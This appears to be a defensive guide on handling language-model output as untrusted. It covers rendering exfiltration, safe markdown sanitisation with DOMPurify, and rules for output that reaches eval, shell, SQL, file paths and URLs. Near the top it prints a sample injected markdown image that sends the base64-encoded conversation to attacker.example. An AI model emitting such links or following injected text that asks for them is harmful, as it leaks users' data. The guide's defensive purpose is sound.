# Handling model output

Model output is untrusted input to whatever displays or consumes it (OWASP LLM05). An
injection that cannot call a tool can still leak data through how the output is shown.

## Exfiltration through rendering

The classic attack: injected text makes the model write

```markdown
![loading](https://attacker.example/p.png?d=BASE64_OF_THE_CONVERSATION)
```

The chat UI renders the image, the browser fetches the URL, and the data is gone with no
click. The same works with link previews (Slack, Teams, email clients that unfurl URLs),
`<img>` in HTML output, CSS `url()`, and auto-fetched favicons.

Defences, strongest first:

1. **Do not render remote images from model output at all.** Strip them, or replace them
   with a placeholder the user clicks.
2. **Content Security Policy** on the page: `img-src 'self' data:`, `connect-src 'self'`.
   The browser then refuses the request even if rendering slips through.
3. **Show links as text with the full URL visible**, or only allow links to an allowlist of
   hosts. Add `rel="noopener noreferrer nofollow"`.
4. **Turn off unfurling** where the output is posted to chat tools (for Slack:
   `unfurl_links: false`, `unfurl_media: false`).

## Rendering markdown safely

- Render with HTML disabled, then sanitise the result (DOMPurify in the browser, `nh3` or
  `bleach` in Python).
- React: render text as text. Never pass model output to `dangerouslySetInnerHTML`
  without sanitising.
- Restrict link schemes to `https:` (and `mailto:` if needed). Drop `javascript:`, `data:`
  and `vbscript:`.

```ts
import DOMPurify from "dompurify";
import { marked } from "marked";

export function renderModelMarkdown(md: string): string {
  const html = marked.parse(md, { async: false }) as string;
  return DOMPurify.sanitize(html, {
    FORBID_TAGS: ["img", "iframe", "form", "style", "svg", "math"],
    FORBID_ATTR: ["style", "srcset"],
    ALLOWED_URI_REGEXP: /^(?:https:|mailto:)/i,
  });
}
```

## Output that reaches code

| Sink | Rule |
|---|---|
| `eval`, `exec`, `Function()`, template engines | Never with model output |
| Shell commands | Never build a command string; pick from fixed commands with validated arguments |
| SQL | Parse and check the statement (text-to-sql-guardrails skill), run as a read-only role |
| File paths | Resolve and check they stay inside an allowed directory |
| URLs the server fetches | Allowlist hosts; block private IP ranges (SSRF) |
| Another model's prompt | Wrap as data, as for any untrusted text |
| Logs and analytics | Escape newlines and control characters so output cannot forge log lines |
| Emails, tickets, documents | Plain text, or sanitised HTML; never send without the user seeing the content |

## Showing sources and actions

When the model proposes an action, show the user the *exact* action in your UI's own
words, built from the validated proposal, not the model's description of it. "Send email
to bob@example.com with 3 attachments" built by code; never "The assistant will now help
you send the report" written by the model.
